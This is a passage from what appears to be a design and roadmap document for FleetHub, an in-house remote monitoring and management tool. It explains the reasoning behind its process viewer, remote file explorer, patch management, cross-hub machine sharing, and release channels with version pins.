— what is running on a PC is inventory in the same sense its disks and its sensor tree are,
and an operator who can open the machine page already reads both in full. Ending a process
is strictly less dangerous than the `shutdown` that gate already covers.

**The list rides the HEARTBEAT, and only while somebody is watching.** Sampling enumerates
every process, opens each one's token to resolve its owner, and asks WMI which of them host
services; the payload is ~60 KB. Neither is affordable on every PC in the fleet forever, and
neither is needed — the question is being asked about one machine, by one operator, for a
couple of minutes. So the console's poll IS the subscription: a read sets a watch
(`processes.note_watch`), and the agent samples every 5 s until the watch lapses ~45 s after
the operator leaves. A machine nobody has open does no process work and sends nothing.

**...but the machine ASKS whether it is watched, rather than waiting to be told.** The first
build learned it from the heartbeat, which is a 10-second tick — so opening the card cost a
heartbeat, then a CPU window, then a console poll, and the first list landed 10-15 seconds
after the click. Long enough that "waiting" had to be a rendered state explaining itself. An
agent has no inbound port, so nothing on the hub can push at it and the only lever is how
often it asks: `GET /api/agent/processes/wanted` every 2 s while idle, which is bearer auth,
one indexed lookup on a one-row-per-machine table and a ~30-byte answer, with no writes on
either side. That is now the *only* thing an unwatched machine does for this feature — the
expensive half is still strictly demand-driven — and the first list arrives in a few seconds.
The heartbeat's `processes_wanted` stays: it is how a machine learns to **stop**, and the
only path for an agent that predates the poll. The console matches it by polling once a
second until the first list lands, then settling to the hub's cadence.

**Listing is deliberately NOT a command.** The obvious design — a `list_processes` command
per refresh — would have written a security-level row into `audit_log` every few seconds for
the crime of reading a list, and that trail is never pruned by design. Commands are for the
two things that change the machine.

**PID reuse is the hazard the whole feature is shaped around.** A snapshot is seconds old by
the time somebody clicks, and Windows recycles process ids within minutes, so a pid alone is
an instruction to kill whatever now holds that number. Every action carries the NAME the
operator saw alongside the pid; the agent re-reads the live process and refuses a mismatch
rather than resolving it helpfully (`ProcessGuard.NameMatches`). Both ends validate, and the
generic `/api/fleet/commands` endpoint refuses these types outright so there is one door.

**Critical processes are refused, and the refusal is shown rather than hidden.** Ending
csrss, wininit, winlogon, services, lsass or smss does not close a program — it bugchecks
the machine. `svchost` is refused for a different reason: it is killable, and killing one
takes every service in it down (for the RPC host, that reboots the box in a minute), so the
refusal points at `restart_process` instead. The agent's copy of the list is the authority
and is checked against the live process; the hub's copy exists so a refusal is immediate in
the console and so a hand-rolled API call never becomes a queued command. `explorer.exe` is
deliberately killable — that is a real helpdesk action and Windows brings it straight back.

**"Restart" means three different things, and the machine decides which.** A process hosting
exactly one Windows service is restarted AS that service (stop, wait, start, wait, and its
running dependents brought back explicitly, which Windows does not do) — killing it instead
leaves the SCM believing it crashed, and a service with no recovery action then simply stays
down. A process hosting several is refused with them named, because there is no honest way
to guess which one was meant. Anything else is relaunched from its own image in the Windows
session it was running in, **as the user who was running it** (`UserSessionLauncher`, via
WTSQueryUserToken) — not as SYSTEM, which would produce a program with no profile, no mapped
drives and no access to the documents it exists to open. This is the mirror image of
`SessionInjector`, which retargets the service's SYSTEM token into a session precisely
because the remote-control helper must be SYSTEM.

**CPU is a rate, so it cannot come from one look.** `ProcessReader` keeps a baseline and
reports the delta over the window divided by (elapsed × logical processors) — the share of
the whole machine, the way Task Manager's Processes tab counts it. The one-look alternative
(cumulative CPU time over uptime) would show a browser that has been open since breakfast at
a permanent 4% while it pins a core right now.

**Remaining gaps.** No per-process disk or network I/O (Task Manager has both; they need
`GetProcessIoCounters` and a second delta, and CPU + memory is what the card was asked for).
No "open file location" or "go to service", no column chooser, and no fleet-wide view — this
is per-machine by construction. The 400-process cap is counted and admitted in the UI rather
than silently applied.

---

## ✅ 13. Remote file explorer (Tools → Files)   ·   hub 1.88.0 + agent 3.33.0; **Open** hub 1.89.0 + agent 3.34.0; context menu hub 1.91.0

Browsing a managed machine's disk, and moving files both ways. The Tools page grows a
**Files** tab: the machine's volumes, then folders, with **Open**, **Download**, **Upload**,
**Copy**, **Cut/Paste**, **Rename**, **New folder** and **Delete**. It answers the two calls
the console previously could not — "the report is on my desktop and I can't open it" and "put
this driver in C:\Temp for me" — which until now meant a SYSTEM shell, because a terminal
moves text and not bytes.

**Browsing is `issue_commands`, and that is the one departure from #12.** The Processes card
reads behind `view` on the argument that a process list is inventory. A folder listing is
not: those are the names of somebody's documents, and the same door reads the bytes inside
them. The capability adds nothing to anyone who already holds it — they can open a SYSTEM
shell on the same machine from the tab next door — while putting it at `view` would have
handed a read of every user's files to everyone who can see a temperature graph.

**A listing IS a command, unlike a process list — for the same reason, read the other way.**
#12 keeps enumeration off the command queue because the console polls it every five seconds
and a security-level audit row per read would drown a trail that nothing prunes. Browsing is
the opposite on both counts: it is human-paced, one click and one listing with no poll behind
it, and "who opened the payroll folder, and when" is exactly what the trail should be able to
answer. So each navigation is one audited command — and the listing itself is POSTed to a
dedicated endpoint rather than returned as command output, because two thousand entries is
~200 KB and the command channel's output is a terminal transcript truncated at 16,000
characters.

**Transfers are two hops through a hub spool, in both directions.** The machine and the
operator's browser are never awake on the same network at the same instant — the assumption
this whole product exists to avoid — so a download is the agent PUTting bytes to the hub and
the browser collecting them from `logs/filespool` when the transfer goes ready, and an upload
is the reverse. Capped at 2 GB either way, expired after an hour with the spooled bytes
deleted, and a folder download is **zipped on the machine** (the hub never sees the folder,
and 200 MB of source becomes 30 MB over the link that is actually slow). Downloads are served
`as_attachment` with an octet-stream type: those bytes are entirely under the control of
whoever put them on that machine, and inline an uploaded `.html` would run as script on the
hub's own origin against the operator's session.

**The upload is two requests, and the split is a CSRF control rather than an ergonomic one.**
Multipart is the one state-changing shape a cross-site HTML form can still produce, so the
endpoint that receives the bytes is inert by construction — it spools them, returns an id,
and touches no machine — and is exempted by name in `app.CSRF_UPLOAD_ENDPOINTS`. The JSON
call that aims them at a folder and queues the command is covered by the ordinary rule. Same
arrangement `packages.upload_package_file` already uses.

**Paths are validated at both ends, and the agent's copy is the authority.** No relative
paths, no `..` component (not to stop an escape — there is nothing to escape — but so the
breadcrumb, the audit row and the command all name the same folder), no device namespaces, no
deleting a drive, and no moving a folder inside itself. There is deliberately **no blocklist
of folders**: the same operator can already read any file on the machine from the Terminal
tab, so a list of forbidden directories would be a map rather than a control.

**Delete is permanent and says so.** The agent runs as SYSTEM with no interactive profile, so
a deletion cannot go to the person's Recycle Bin — it would land in SYSTEM's, where they
cannot reach it. The confirmation names every item and states there is no undo, which is a
better answer than an undo only a disk editor could use.

**Open (hub 1.89.0 + agent 3.34.0).** The tab could move bytes and nothing else; opening
something meant typing a path into a SYSTEM shell, which starts the program in session 0
where the person at the PC never sees its window. Open answers two questions and neither is
defaulted. *Where*: here in the console, or on the machine. *As whom*, for the machine:
`run_as=user` goes through the existing `UserSessionLauncher` — the signed-in person's token,
profile and desktop — and `run_as=system` is this service's own hidden context, refused
outright for a document. Neither answer is remembered between opens, because "as SYSTEM"
chosen for an installer and silently reapplied to somebody's spreadsheet is the exact
surprise the two modes exist to prevent. Non-executables go through `explorer.exe`, so the
file opens in whatever is registered in the **user's** hive rather than in a guess made here.
Opening *in the console* is the existing `fetch_file` transfer rendered rather than saved,
and what it renders is an **allowlist, not a convenience**: a blob URL inherits the origin of
the page that made it, so `html`/`htm`/`svg` are absent on purpose and anything unlisted keeps
the Save link and says why. 10 MB ceiling, checked before the transfer starts. Gated on its
own floor, `MIN_OPEN_AGENT`, rather than the panel's — a 3.33.x machine browses, copies and
downloads perfectly well, and taking four working tools away to explain a fifth is the wrong
trade mid-rollout.

**The verbs moved to a right-click menu (hub 1.91.0, hub-only).** They lived in a toolbar
above the list, which is the one place they are not: they act on rows. The location bar keeps
Up, path, Go and Refresh — which act on the *view*. Selection follows Explorer's rule
(right-click inside a selection keeps it, outside replaces it, empty space is about the
folder), and inapplicable entries are greyed rather than omitted so the menu says the same
thing on every row. **Open now means open it HERE**: nine opens in ten are somebody wanting
to look at a log, and that was two radio buttons and an OK away while the default under the
pointer was a process on somebody's desktop; starting something on the machine is its own
entry one line down and keeps the account choice. Two consequences — the 3.34.0 floor now
guards only the remote launch, so a machine mid-rollout can still be looked at; and with no
toolbar there is no non-mouse path to Delete, so the rows carry a roving tabindex (arrows
move, Enter opens, Space and the Menu key open the menu, Escape closes). Same shape as #12's
process rows, and for the same reason.

**Remaining gaps.** No drag-and-drop, no multi-file upload (one file per push), no folder
upload, no editing in the console (preview only, and only for the allowlisted types above),
no search within a folder, and no progress bar for a transfer in flight — the panel says
which stage it is at, not how far through. The 2,000-entry listing cap is counted and
admitted in the UI rather than silently applied.

**Send folders to another PC, live (hub 1.179.0 + agent 3.51.0).** One or more folders,
right-click, *Send to another computer…*: the source agent streams them in numbered 1 MiB
chunks to the hub (`folder_relay.py`), the target agent long-polls the same chunks back out
and writes each file in place as it completes. The hub keeps a 24 MiB window per copy and
makes a sender that gets ahead wait, so there is **no size cap** and nothing is spooled to
the hub's disk. The two ends are separate commands (`stream_send`, `stream_receive`), queued
only by the send route, which checks scope on BOTH machines -- the target arrives in the body,
where `require_machine` cannot see it. **Copy only**, on the owner's call (2026-11-14): a move
is a copy plus a delete, and the delete would run on the strength of a target that only
thinks it finished. Rejected: spooling the whole folder on the hub (2x disk, reintroduces the
2 GiB cap); agent to agent (agents only dial out); one long streaming response (a TLS
terminator may buffer it -- the remote relay found the same); zip on one side, unzip on the
other (a zip's directory is at its end, so nothing lands until the last byte does). Files are
read with `FileShare.ReadWrite | Delete` and no shadow copy, so an exclusively-open file is
skipped and named rather than failing the copy -- a VSS snapshot was rejected as minutes of
setup and gigabytes of diff area for what is usually a handful of folders.

**Files as well as folders (hub 1.180.0 + agent 3.52.0).** The first version took folders only,
which was read too literally from the request; an operator migrating a PC wants the odd file
too. A picked file is one file record at the top of the stream, so the RECEIVER needed no
change and stays at 3.51.0, and the hub needed none either -- it only ever had paths. What did
need the source agent: the sender refused anything that was not a folder, and the backup walk
skipped a file root as "does not exist" while the run went green, which is why the console
gates a selection holding a file on MIN_PICKED_FILES_AGENT (3.52.0) for the SOURCE PC -- and
so does the hub (files.picked_files_refusal), because a console-only gate leaves the silent
backup failure open to any other client. The hub cannot tell a file from a folder by its path,
so on an older agent it accepts only paths that the folder listing it served minutes ago shows
as folders. Rejected: requiring 3.52.0 for every selection, which would take the folder backup
away from the whole stable fleet to protect a case only a file hits.

**One-off folder backup (hub 1.179.0, no agent change).** *Back up…* in the same menu is the
Backup tab's "Back up now" with `paths`: the same request slot, dispatcher, throttle and
cancel, as trigger `selection`. It is always a full in a chain of its own, and **selection
chains are kept apart from the schedule** -- `latest_chain` skips them, `files_due_at` ignores
them, and rotation keeps `keep_chains` of each kind -- because a selection counted as the
machine's newest chain would have the next incremental extend it, slip the schedule a whole
interval, and rotate a real generation out to keep it. It needs only a destination and a key,
not a switched-on schedule. Rejected: a separate request queue (two backups racing for the
one-run-per-machine rule), and zipping to a path on the same PC (not off-machine, so not a
backup).

---

## PRD v2.0 triage   ·   2026-08-31

Where items #14 and up came from. A *Product Requirements Document* v2.0 ("Advanced RMM
Platform", dated 2026-08-28) was written against the RMM market rather than against this
codebase, and the two disagree about what this product is. Its §3 specifies Kubernetes
microservices, a multi-tenant control plane, a C++/Rust cross-platform daemon, gRPC, and
Prometheus/Cortex over PostgreSQL; its §5 asks for 100,000 endpoints per cluster, a 99.99%
SLA and SOC2 Type II at launch. FleetHub is one Flask app and a SQLite file behind a WinSW
service, talking to a C# Windows service over an HTTPS heartbeat and a command queue. That
is not a v2 of this; it is a different product.

So the document was treated as an **idea source, not a specification**. What follows is
what survived, and why the rest did not. The two decisions that framed the triage:

- **Internal now, MSP later.** The audience is one helpdesk group, not managed-service
  clients. Multi-tenancy, white-label reporting, per-client billing and the plugin
  marketplace therefore drop out entirely. What is kept is the discipline of not
  *foreclosing* tenancy: new tables carry their own owning key rather than assuming one
  fleet, and no new code reads "the machine list" as a global.
- **Statistics first, AI on top, and not one vendor's AI.** Every AI requirement in the PRD
  is downstream of data this hub does not yet collect, which is why none of them is near
  the front. When they arrive, correlation and scoring are ordinary statistics over stored
  outcomes — explainable and testable — and any language layer above them sits behind a
  **pluggable provider**, configured the way `authconfig.py` already makes OIDC pluggable
  (validate / merge / to_env / redacted, plus a settings page). No provider is privileged
  by the schema.

| PRD item | Verdict |
|---|---|
| FR-01 Asset discovery | **Partial.** AD/LDAP computer sync is #4. The subnet sweep and shadow-IT flag are built (hub 1.125.0, agent 3.37.0); Intune sync is not → **#18**. |
| FR-02 Monitoring | **Mostly done.** CPU, RAM, disk, network and thermal all ship. GPU and disk-I/O counters are a small addition to an existing reporter. Event-log mining → **#16**; anomaly baselining shipped with **#17** (hub 1.124.0, `correlate.baselines`). |
| FR-03 Alert brain | **Done** — grouping, the causal claim, anomaly baselining, the recommended-fix wording and the join onto #16's event rows ship in hub 1.124.0 (**#17**, `correlate.py`); the `event.*` rules variable, so a counter can be alerted on rather than only read, in hub 1.128.0 (`rules.py` / `events.py`). |
| FR-04 Automation | **Largely done.** Rules, scripts and multi-step packages cover the scripting engine, the conditional logic and the script library. Self-healing watchdogs → **#20**. The drag-and-drop workflow builder and the RPA "new user creation" flow are **rejected**: a visual builder over a rules engine one team uses is UI for its own sake, and AD/Exchange/Teams provisioning is a different product. |
| FR-05 Patching | **Missing entirely** → **#14**, the first thing built. |
| FR-06 Remote access | **Done** — remote view/control, an interactive terminal and hub-proxied file transfer all ship. Session recording and malware-scanning on upload → **#19**. |
| FR-07 Security | Encryption-key escrow → **#19**. Shadow-AI detection is cheap and lands there too: it is an inventory query, not a new channel. EDR integration is **deferred** — there is no EDR here to integrate with, and the requirement is an API shape rather than a feature. |
| §5 NFRs | **Rejected as written.** 100k endpoints, 99.99% and SOC2 describe a hosted platform with a team behind it. The NFRs this product can actually be held to are the ones already implicit in the code: an agent that stays invisible, a heartbeat that degrades gracefully, and a hub that survives its own restart. |
| §6 UI | Dark/light ships; mobile is **#11**, in flight. Keyboard-first is a **UX principle**, recorded here rather than tracked as a feature. |
| §7 Integrations | **Rejected.** The outbound webhooks in `notify.py` already cover the real need. PSA sync, ITSM connectors and a plugin marketplace are all MSP-shaped. |
| §9 KPIs | **Rejected.** "500+ community scripts on day one" and an eNPS target do not describe this. |

One item below — **#15** — is not from the PRD at all.

---

## ✅ 14. Patch management (OS + third party)   ·   hub 1.92.0 + agent 3.35.0

The largest real gap the triage found, and the one the console is most obviously missing:
nothing here answers "is this fleet patched?". The insight that sizes it is that **patching
is the package engine with a vendor-supplied catalog**. `packages.py` already has sources,
sha256-pinned blobs, detection rules, multi-step recipes, a dispatch/reconcile loop,
per-target state, cancel and retry-failures. None of that gets rebuilt; a patch run is a
deployment whose contents came from Windows Update instead of from an operator.

**Inventory is change-only on the heartbeat**, the way `BiosInventoryReporter` and
`NicReader` already report. Two sources on the agent: the `WUApiLib` COM search interface
for OS and driver updates, and `winget upgrade` for third-party. COM is preferred over
`UsoClient` or the `PSWindowsUpdate` module because it returns structured results and needs
nothing installed that is not already on the machine.

**An install is confirmed by re-reading inventory after the machine comes back, never by an
exit code.** This is the discipline `FirmwareFlasher` established and it is here for the
same reason: a patch that reports success and did not apply is a failure that looks like a
success, which is the direction that hurts. A run therefore stays in `rebooting` — for a
day if need be — rather than being closed by the command result.

**Approvals are fleet-wide per update; windows are per group.** Approving a KB is a
statement about the patch, and it does not become a different patch on a different desk.
*When* it may run is the thing that legitimately varies, so the maintenance window carries
the scope. Auto-approval of security and critical classifications is a setting, not a
default. **Emergency push** is a run that ignores every window, gated on a new
`manage_patches` capability — its own toggle rather than a reuse of `deploy_packages`,
because forcing a reboot outside an agreed window is a different thing to hand someone than
pushing an installer inside one.

Hub side is `patches.py` (`machine_patches`, `patch_approvals`, `maintenance_windows`,
`patch_runs`, `patch_run_targets`, and a `tick()` registered beside `packages.tick`) plus
`patches_web.py` and a Patches page. Agent side is `Patch/PatchInventoryReporter.cs` and
`Patch/InstallPatchesExecutor.cs`.

**The Linux half reports and does not install** (hub 1.123.0, agent-linux on `main`; see #22).
`apt` and `dnf` joined `SOURCE_KINDS`, and `agent-linux/src/FleetHubAgent/Patch/` scans with
`apt-get -s upgrade` or `dnf -C check-update` on its own inventory loop. A Linux machine's uid
is a package NAME rather than a KB, which `normalize_uid` already accepted. No installer:
that agent's capability report names four commands and `install_patches` is not among them,
so `create_command` refuses one — which is what stops the patch scheduler queuing work a
Linux box cannot answer, rather than each scheduler being taught the difference.

**Built so the AI half needs no schema change later.** `patch_run_items` — the third table,
one row per update actually attempted per machine — records the machine's model and OS build
beside each outcome from the first release, so the PRD's "stability scoring" becomes a query
over history rather than a migration. No scoring is implemented; the columns cost nothing and
their absence would have cost a schema change.

**All three open parameters were resolved in the build.** Retention is
`patches.inventory_retention_days` (30 days), because `machine_patches` is one row per update
per machine and nothing else prunes it — a fleet that stopped reporting would otherwise show
a compliance figure that had not been true for months. Supersedence needed no tombstone: a
run carries a **selection rule** rather than a snapshot, resolved against each machine's own
inventory at dispatch, so a machine that was offline on Tuesday gets Wednesday's approved set
instead of a stale list, and `patch_run_items` is the record of what was actually attempted.
The reboot is agent-initiated inside the window under a per-window `reboot_policy`
(`never` / `if_required` / `always`, defaulting to `if_required`) rather than a separate
verb — never leaves a fleet permanently one restart short of being patched, always restarts
machines that did not need it.


### FleetHub is the only thing that installs updates · hub 1.155.0 + agent 3.47.0 (issue #140)

**Approving an update installed nothing, and the console never said so.** Runs came only from
*Run patches*, and a window only *gated* runs that already existed, so a fleet with approvals and
windows and no run sat unpatched under "No patch run yet." The updates the owner saw install were
Windows' own automatic ones -- which is also why nothing ever restarted through FleetHub, and why
a *declined* update could still install. The owner's decision on the issue: **FleetHub is the
only thing that installs updates, and what is approved installs on a run.** Two per-window
switches, both **off by default, existing windows included** (turning either on starts changing
PCs at the window's next opening, which should be somebody's click, not a side effect of a hub
update):

- **Install approved updates automatically** (`auto_run`). When the window opens,
  `patches.open_window_runs` creates one `approved` run for the covered machines that report
  at least one approved update and are not already waiting in another open run. Each machine
  gets at most one run per occurrence (keyed on `(window_id, window_start)`), so a
  minute-by-minute scheduler does not repeat itself, while an update approved an hour into the
  window still gets a small run that night.
  `window_occurrence` is factored out of `window_is_open`, so the spill past midnight belongs to
  the opening that started it. The run's `window_end` is the occurrence's, so a dark PC expires
  with the night and next week makes its own run. A window with nothing approved creates nothing.
- **Only FleetHub installs updates on these machines** (`own_windows_update`). The agent sets
  `AU\NoAutoUpdate=1` and `SetDisableUXWUAccess=1` (Settings loses *Install*), recording what it
  wrote under `HKLM\SOFTWARE\FleetHub\UpdateControl` so switching off or uninstalling removes
  only its own values. It reports `fleethub` / `windows` / `managed_elsewhere` in the patch
  inventory, and `patches.reconcile_control` queues `set_update_control` wherever that
  disagrees with the windows (any enabled covering window that says so wins). Only an
  identical repeat of the newest recent command is held back for half an hour; a reversal goes
  out at once. **Only machines that have reported a state are sent anything** -- that
  is the version gate, so a 3.46 agent and every Linux/Android agent are left alone without a
  version comparison.
- The Approved tab and the empty Runs tab now say that approving does not install.

**Command-line installs.** A standard user cannot install updates from PowerShell or cmd at
all (a WUA install needs elevation), and the two policy values close the Settings and
automatic paths. **A local administrator can always delete HKLM policy**, so for them the
guarantee is detect-and-repair: every agent WUA session identifies itself as `FleetHub`, the
agent reports Windows Update history entries installed by any other client as
`outside_installs` (shown on the Patches page), and an admin who deletes the keys is reported
as `windows` and taken back on the next pass.

*Rejected:* one fleet-wide switch (the owner wants to pilot per window, and a PC in no window
keeps Windows' own updates, which is the safe failure); overwriting keys Group Policy or Intune
already sets (GP rewrites them every ~90 minutes, so the two would fight forever -- such a PC is
`managed_elsewhere` and reported); creating runs on approval (an approval has no hour attached);
one standing run per window (a year of patch nights in one row, and nothing expires a dead PC);
gating on agent version in the hub (an updated agent that has not scanned yet has no state to
reconcile either way); a `MIN_*_AGENT` constant in `patches.js` (nothing in the console is
offered per machine -- a PC whose agent has not reported is listed as waiting for it).
Defender signatures are expected to keep updating through Defender's own engine with
`NoAutoUpdate` set; that is checked on a real PC before rollout (*Owed locally*, item 15).
---

## ✅ 15. Cross-hub machine sharing   ·   hub 1.94.0

Not from the PRD. A colleague running his own hub wants a second pair of eyes on his PC. He
shares **that one machine** with another hub, granting only remote view; it appears in the
borrower's machine list and does exactly that and nothing else. Widen the grant and it does
more. The requirement that shapes the whole design is the negative one: the borrowing hub
must never be able to repoint the agent — not its `HUB_URL`, not its
`AGENT_ENROLLMENT_SECRET`.

**That guarantee comes from removing the channel, not from adding a check.** An agent has
exactly one home hub, and the borrowing hub never speaks to it: hub B calls an API on hub A,
hub A validates the grant and queues the command on **its own** queue to **its own** agent.
The agent is never told hub B exists. So there is no permission to get wrong and no request
to filter — a fully compromised borrowing hub can still only ask hub A for actions inside
the grant, and neither the hub URL nor the enrollment secret is an agent command verb in the
first place. Both are install-time config on the machine, which is why `settings.py` refuses
to hold secrets at all and `fleet.py` already says an agent must ignore anything that would
redirect it.

**A shared machine is never enrolled on the borrowing hub.** No row in its fleet or
enrollment tables, excluded from its fleet-wide operations and its counts, and badged as
borrowed everywhere it appears. It is somebody else's machine seen through a window, and the
console should never let that blur.

**`apitokens.py` is the pattern, one level up.** It already implements the hard part — *a
token holds a SUBSET of its owner's capabilities, intersected LIVE* — along with a
single-use expiring grant flow (`create_grant` → `redeem_grant` → `mint_token`),
`normalize_capabilities` and revocation. A peer hub takes the device's place; the one
addition is that a share is also scoped to a single machine. Pairing reuses that trio
directly: hub A generates a one-time code and its URL, the operator pastes it into hub B,
which redeems it for a long-lived peer token. Administrative capabilities are refused at
share time, mirroring `DEVICE_FORBIDDEN_CAPABILITIES`.

**Nothing rides along implicitly — the owner picks each capability.** In particular `view`
does not travel with `remote_control`. A remote-view-only share shows a stub: hostname,
online state, a Connect button, and no telemetry at all. `view` is its own toggle everywhere
else in this product, and quietly bundling it here would make the smallest possible share
bigger than "look at my screen", which is the exact case the feature exists for.

**Expiry is optional per share**, because both shapes are real: a few hours for "come look at
this", none for two hubs that habitually cooperate. Revocation is immediate and must **kill
sessions in flight**, not merely refuse the next request. Every borrowed action is audited on
both hubs; hub A's trail is the authoritative one and names the peer hub and the remote
operator beside the action.

**Built as specified above, hub 1.94.0**, in `sharing.py` (the model, Flask-free) +
`sharing_web.py` (the peer API, the console API and the page) + a Sharing page, with the
peer plane for remote control living in `remote_web.py` beside the console and agent ones —
everything a session start needs (ICE, minted TURN credentials, stream clamps) is already in
that closure, so what moved was the *gate*, not the mechanism. **No agent release is
involved, and that is the design rather than a scheduling accident**: the agent is never told
the borrowing hub exists.

Four implementation-level decisions worth recording, none of which the spec above forced:

- **Shareable capabilities are an ALLOW-LIST of three** — `view`, `issue_commands`,
  `remote_control` — where `apitokens.py` uses a deny-list. A device belongs to one of your
  own operators, so a capability added later is one they could already exercise; a peer hub is
  a different organisation's console, so a capability added next year is *not* shareable until
  somebody decides it is. The three are also the only ones that mean anything about ONE
  MACHINE: approvals, windows, destinations, the package library, rules and the audit trail
  are statements about hub A's own configuration, with no per-machine slice to hand over.
  Sharing a machine is not a way into a hub.
- **A lapsed share is refused BY NAME, not degraded quietly.** The live intersection is
  against the *creator's* permissions, and a creator whose access came through a mapped
  directory group has none once their session ends — so a politely-smaller grant would show a
  borrowing operator a machine that had simply stopped working. It reports which capability
  lapsed, and hub A's console shows the share as suspended.
- **What a peer sees of a machine is a projection, not the asset record.** No serial, asset
  tag or service tag, nothing from Active Directory. An allow-list, so a field added later
  does not start travelling on its own.
- **A peer reads back only its own rows** — its own commands, its own remote sessions —
  keyed on an `issued_by` of `peer:<peer_id>/<claimed-operator>`. The peer id and not its
  label, because a label is a display name an admin can edit and this is an identity.

**All four open parameters resolved.** Telemetry is **proxied live, never mirrored**:
revocation has to kill sessions in flight, and a mirrored copy of somebody else's fleet data
would outlive the grant that justified it — `borrowed_machines` is a rendering cache and
nothing else. **One share is strictly one machine**, because the row is the unit of grant,
audit and revocation, and revoking one must not be a re-negotiation of the other. A borrowed
machine is **keyed on its share id**, never on its hostname, so a collision with a local name
is not a case that arises. And while hub A is unreachable the borrowing hub **keeps showing
the machine, badged with when it was last heard from** — stale outranks online/offline in the
UI, because it is a statement about a different thing — with every action refusing by naming
the owner hub rather than failing generically.

---

## 🚧 21. Release channels — stable / beta, and version pins   ·   hub 1.93.0 + agent 3.35.0 · pins hub 1.166.0 + agents (next releases)

Not from the PRD. Everything in this product updates from `main` and reaches everything at
once: a signed agent manifest landing on main starts upgrading the whole fleet within about
fifteen minutes. That is the right default and the wrong only option, because it means a
release is tested for the first time on every endpoint simultaneously. A **beta** channel
gives a handful of machines the build first — a fleet default plus a per-machine pin, so the
pilot ring is a few rows rather than a second fleet.

**The hub sends a channel NAME, never a URL, and that is the whole security argument.**
`State/RuntimeConfig.cs` already forbade the hub from redirecting where an agent gets its
code, and enforces it with an allow-list rather than a rule to remember. A name does not
break that: the agent holds BOTH manifest URLs compiled in and the hub picks between them, so
the worst a compromised hub can do is move a machine onto the other train — where the manifest
is still signed by the same offline key and the binary's sha256 is still checked against that
signed value. It cannot introduce a destination the agent did not already trust. A URL from
the hub would have made the hub the trust root; this does not.

**One increasing number sequence, shared by both channels**, because `VERSIONING.md` forbids
suffixes and four comparators enforce it. Beta is not parallel numbering; it is where a number
appears *first*. Two things follow, and they are what keep this feature small:

- **Promotion is a file copy.** `agent.manifest.beta.json` over `agent.manifest.json`. Every
  pilot machine is already at that version and does nothing; every stable machine updates to
  it. Nothing is renumbered and no machine is asked to move backwards.
- **Leaving beta does not roll anything back.** Every updater installs only what is strictly
  newer, so a machine that took a beta keeps it and simply stops updating until stable catches
  up — which, for a promoted beta, is immediately. Building a downgrade would have meant
  defeating the guard that currently stops a replayed or rolled-back manifest being installed.
  The console says "ahead of stable" instead, because a PC that quietly stops updating looks
  broken and this is the one place an operator will be surprised.

**The channel does NOT travel the `agent_config` channel**, and that is a deliberate
departure. That payload is fleet-wide and content-hashed, so a per-machine value would give
every machine its own hash and destroy the caching that keeps the 10-second heartbeat a
two-field response. The channel rides as its own per-machine field in the heartbeat reply
beside `processes_wanted`, with its own parser on the agent — the two must not be able to lose
each other, for the reason the watch flags already document.

**The hub's own channel selects a git REF rather than a manifest**, because the hub has no
manifest: it reads `HUB_VERSION` out of `app.py`. Beta hubs track a `beta` branch. The client
follows the agent's shape — a second signed manifest in `hub/`, which the hub's self-updater
already mirrors wholesale.

**`sign_release.py` needed no change.** It already took `--manifest`, so beta is the same
signer, the same key and the same bytes-exact discipline writing one file over. `release.ps1`
grew `-Channel`, which also tags the release `agent-v<version>-beta` and marks it a
prerelease — for humans reading the releases list, since the filename is what actually decides
who installs it. Both new manifest pairs are pinned `-text` in `.gitattributes` **before** the
first beta is published, because a line-ending rewrite between signing and serving is
indistinguishable from tampering.

**Beta follows a newer stable (hub 1.166.0).** A stable-only release (a hotfix cut on
`main` while beta still says 3.38.1) used to reach every machine *except* the pilot ring. The
hub now separates the **chosen** channel (pin, else fleet default) from the **delivered** one.
While stable's manifest is strictly newer than beta's, a beta machine is told stable, and the
next beta that passes it flips it back (`channels.delivered`). It switches only when both
versions are known, because a wrongly delivered "beta" costs nothing (strictly-newer guard),
while a wrongly delivered "stable" installs a build nobody chose. This is a hub-only change and
works with every agent in the field. Rejected: having the stable release script also rewrite
`agent.manifest.beta.json` (it only covers releases cut through the script, and it puts a stable
tag into the beta file), and an agent that reads both manifests (correct, but it reaches no
machine until a new agent does, and the owner wanted the hub to own it).

**Exact-version pins per platform (hub 1.166.0 + Windows 3.49.0 / Linux 0.4.0 / Android
0.4.0).** Operators wanted to stop automatic updates and review a release before the fleet
takes it. **Settings → Fleet** has, per platform, *Automatic* or *Pinned to a version*. A
pinned platform installs exactly that version, forward or back. A pin at the running version
*is* "auto-update off", and raising it is the approval. The heartbeat carries
`update_policy: {mode, version}`. As with the channel, it is a name and never a url: the agent
builds `<agent>/manifests/<version>.json` from a compiled-in base on `main`, which each release
script now writes as a byte copy of the signed channel manifest.
- **Absent means unchanged, explicit `auto` releases.** This is the opposite of the channel's
  rule, deliberately: one heartbeat whose hub failed to resolve the policy must not release a
  hold for long enough to install the release under review. The pin is persisted for the same
  reason (a check on boot before the first heartbeat).
- **A downgrade is now possible, and that is the security cost.** A compromised hub can pick any
  signed version on `main`, including an old one, where before it could only pick a train.
  Revocation is deleting that version's manifest (SECURITY.MD). `ReconcileAfterBoot` now
  requires *equality* with the target. "At least" read a downgrade whose swap failed as a
  success.
- **Android cannot downgrade** (PackageInstaller refuses a lower versionCode), so a lower pin is
  refused on the device and explained on the machine page rather than retried.
- **One rule, one file.** The pin parse and the install decision live in
  `agent-shared/UpdatePins.cs`, which each agent's csproj links in. Everything else in the three
  agents stays a per-platform port. Three copies were what SonarCloud's duplication gate refused
  on #177, and a pin that reads differently on one platform would fail silently.
- **Old agents ignore the field** and keep updating automatically. `channels.PIN_AWARE_AGENT`
  is the compatibility table that says which machines a pin binds.
- **The dashboard measures a pinned platform against its pin**, so a fleet held for review does
  not read as outdated.
- Rejected: **"approve up to X" caps** (simpler, works with the one-version manifests, but
  cannot roll back, which the owner asked for); **per-machine pins** (the per-machine control is
  the channel); **the hub sending a manifest url** (it would make the hub the trust root).

**Open parameters.** Whether an abandoned beta should expire — a machine left on one is the
failure this design cannot see by itself. Whether the ring should become a rule rather than a
column once it outgrows a handful. Whether `install.ps1` should take a channel, so a machine
can be born into the ring.

---

## 🚧 16. Event log mining   ·   hub 1.118.0 · agent 3.37.0

Windows Event Log (Security, Application, System) ingested on the agent and correlated into
alerts — the PRD's example, 4625 failed logons, is the right one. This is the first genuinely
**high-volume** channel this product would carry, and that is the whole design problem: a
SQLite hub cannot hold raw logs for a fleet, so filtering happens **on the machine**, against
an operator-defined set of event IDs and levels, and only matches travel. Retention is decided
before the first row is written, not after.

Its real value is as an input to #17, which is why it comes first.

